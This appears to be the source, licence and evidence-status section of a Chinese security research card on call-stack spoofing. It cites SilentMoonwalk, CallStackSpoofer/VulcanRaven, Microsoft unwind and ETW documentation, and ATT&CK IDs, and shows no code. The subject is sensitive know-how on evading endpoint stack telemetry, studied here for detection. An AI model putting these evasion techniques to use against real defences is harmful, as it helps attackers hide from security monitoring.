| 标题 / 来源 | 发布者 | 原始地址 | 版本 / 固定提交 | 许可 | 本卡参考范围与适用条件 |
| --- | --- | --- | --- | --- | --- |
| SilentMoonwalk（Desync/Synthetic 调用栈伪造） | klezvirus（Alessandro Magnosi、Arash Parsa、Athanasios Tserpelis 等） | <https://github.com/klezvirus/SilentMoonwalk> | commit `c9ad49f9d0a0e84c6345a991b82e011b03f6f8a6`（上游 README 注明仅在 Win10 `10.0.19044.1706` 21H2 测试） | BSD-3-Clause（[LICENSE](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/SilentMoonwalk/LICENSE)） | 仅静态阅读 `SilentMoonwalk.cpp` 的 `BaseThreadInitThunk`/`RtlUserThreadStart` 帧大小思路、Synthetic 栈布局与 `UNWIND_CODE` 枚举定义；上游硬编码 `+0x21`/`+0x14` 与 `%12` 取整缺陷仅作对照说明，本卡不复制其源码 |
| CallStackSpoofer / VulcanRaven（合成调用栈） | WithSecureLabs | <https://github.com/WithSecureLabs/CallStackSpoofer> | commit `8d8d9ab7501090c9aec6243610b09c88082d1889` | Apache-2.0（[LICENSE](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/CallStackSpoofer/LICENSE)） | 仅静态阅读 `VulcanRaven.cpp` 的 `totalStackSize`/`UWOP_SET_FPREG` 与 `push rbp` 配合注释；本卡保守拒绝 `SET_FPREG` 而不采用其跨帧 RBP 补丁策略 |
| RtlVirtualUnwind / RtlLookupFunctionEntry（Win32 API 文档） | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlvirtualunwind> ；<https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtllookupfunctionentry> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`（`RtlVirtualUnwind` 文档 `ms.date` 2024-02-02）；本卡亦核对本地页第 66–168 行（x64 无 `HandlerData` 参数、7 参签名与 6 类尾声标记） | 文档 CC BY 4.0（[LICENSE](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/sdkapi/LICENSE)）；代码示例 MIT（[LICENSE-CODE](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/sdkapi/LICENSE-CODE)） | `FnUnwind` 7 参数 typedef、`UNW_FLAG_NHANDLER = 0` 不调用异常处理器、尾声标记列表与 `RtlLookupFunctionEntry` 查表语义；适用 Windows 10/11 x64 |
| PE Format（`.pdata` 异常目录）与 ETW StackWalk class | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> ；<https://learn.microsoft.com/en-us/windows/win32/etw/stackwalk> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583` | CC BY 4.0（[LICENSE](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/win32/LICENSE)） | `.pdata` 在 `DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION]`（目录 3）与 `StackWalk` 类型 32、GUID `{def2fe46-7bd6-4b80-bd94-f57fe20d0ce3}`、`EVENT_ENABLE_PROPERTY_STACK_TRACE` 启用条件 |
| Windows SDK Downloads 与 MSVC（cl/ml64）工具集说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | 按 D02 基线 Windows SDK 10.0.22621、MSVC 19.3x（VS 2022 x64）；`PROCESS_MITIGATION_*` 与 `GetProcessMitigationPolicy` 用 SDK 头文件定义 | 官方工具与文档各自许可 | 构建命令、`GetCurrentThreadStackLimits` 与 `GetProcessMitigationPolicy` 头文件/库依赖基线；未在本卡环境实测 `cl` 编译 |
| MITRE ATT&CK：T1106 Native API；T1562 Impair Defenses；T1562.001 Disable or Modify Tools；T1027 Obfuscated Files or Information | The MITRE Corporation | <https://attack.mitre.org/techniques/T1106/> ；<https://attack.mitre.org/techniques/T1562/> ；<https://attack.mitre.org/techniques/T1562/001/> ；<https://attack.mitre.org/techniques/T1027/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注，关联理由见「对应检测观测」） | 主编号 `T1106`；栈伪造关联 `T1562`/`T1562.001`（限栈遥测规避意图，本卡不篡改安全工具）与辅助 `T1027` |

### 许可

本卡的说明文字、配置示例、日志示例与 C++17 代码均为本项目原创撰写，采用 **MIT** 许可；代码未复制 SilentMoonwalk、CallStackSpoofer/VulcanRaven 或 Microsoft 示例源码。机制分析参考了 SilentMoonwalk（BSD-3-Clause，原版权 `Copyright (c) 2022, Alessandro Magnosi, Arash Parsa, Athanasios Tserpelis`）与 CallStackSpoofer/VulcanRaven（Apache-2.0）的设计思路，若后续二次改写直接移植其源代码片段，须随副本保留对应 BSD-3-Clause / Apache-2.0 许可文本。引用的 Microsoft 文档事实与参数定义按 **CC BY 4.0** 署名 Microsoft Learn/MicrosoftDocs（代码示例许可为 MIT），MITRE ATT&CK 编号与名称按 **CC BY-SA 4.0** 标注 The MITRE Corporation。库内《来源说明：调用栈欺骗》另记录 SilentMoonwalk 的 `AddressHunter.h` 注明源自 PIC-Get-Privileges 并随 SilentMoonwalk 以 BSD-3-Clause 分发；本卡未使用或复制该头文件。

**证据状态声明**：`文档核对`。本卡编写与修改过程仅做库内规范、范例、上游源码与本地归档官方文档的静态核对，**未运行 `cl` 编译、未在 Windows 10/11 上执行、未采集 ETW/ETW-TI/Sysmon 实机事件**；所有日志时间戳与示例 `ret_rva`/`entries` 数值均为示意值。后续在隔离靶场完成编译与实测并核对退出码、日志和遥测判据后，方可按仓库证据分级流程调整证据状态。
